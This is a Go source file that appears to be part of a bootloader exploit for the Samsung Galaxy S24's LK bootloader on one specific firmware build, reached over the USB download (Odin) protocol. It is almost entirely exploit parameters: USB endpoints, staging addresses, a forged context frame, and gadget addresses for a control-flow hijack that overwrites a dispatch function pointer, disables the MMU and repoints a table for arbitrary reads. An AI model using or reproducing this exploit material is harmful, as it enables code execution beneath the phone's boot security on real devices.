// SPDX-License-Identifier: GPL-2.0-only
// Copyright (C) 2026 Ivaylo Ivanov <ivo.ivanov.ivanov1@gmail.com>
//
// specifics for S24's s-lk loaded at 0xf4800000
// used firmware: S921BXXSIEZJ1

package main

// every gadget address below was located in the stock lk.bin and is only
// valid for that exact bootloader build (bit 4, INS fw)
const (
	usbVendor  = 0x04e8
	usbProduct = 0x685d
	usbIface   = 1
	usbEpOut   = 0x01
	usbEpIn    = 0x81
)

// download-protocol transfer tuning thing
const (
	outBase	= 0xc8000000

	bigBlock	= 0x100000
	bigBegin	= 0x2100000
	cpdnThreshold	= 0x2000000
	walkStep	= 0x100000
)

// scratch dram used while staging the exploit. identity mapped
const (
	payloadBase = outBase    // staged payload lands here
	ctxAddr     = 0xe0200000 // forged CONTEXT_RESTORE frame
	mmuoffStack = 0xe0210000 // forged stack for the ldp/br reload gadget
)

// LK gadgets and data pointers used by the control-flow hijack
const (
	replyErrPtr = 0xf4f314ce // error-reply buffer pointer; becomes x0 at the hijack
	replyDispat = 0xf4c798c0 // error-reply dispatch fn-ptr (_DAT_0x8a0) we overwrite

	pitPtr      = 0xf4f314be // v3_priv.pit (6-byte packed) -> repoint for arbitrary read | (Unverified!)
	commandMode = 0xf4f3148a // v3_priv.command_mode word; 1 == GET (upload) mode

	ctxRestore  = 0xf49488e0 // mov sp,x0; load ELR/SPSR from [x0+0x100]; restore x0..x30; eret
	cleanDcache = 0xf482850c // set/way clean of all dcache levels; returns via x15(=x30)
	mmuDisable  = 0xf48289e4 // clear SCTLR_EL1.M|.C; isb; plain ret (x30 unauthenticated)
	ldpBrX2     = 0xf480c77c // ldp x29,x30,[sp],#0x20 ; br x2 (reload x30 from stack, jump x2)
)

// spsrEl1hMasked selects EL1h with all of DAIF masked, so no interrupt can
// fire into stale vectors between CONTEXT_RESTORE's eret and the payload.
const spsrEl1hMasked = 0x3c5

// odin request opcodes used here. reply is 8-byte [echoed-op, ret] pair.
const (
	opSession  = 100
	opPit      = 101
	opXmit     = 102
	subTrigger = 9
)
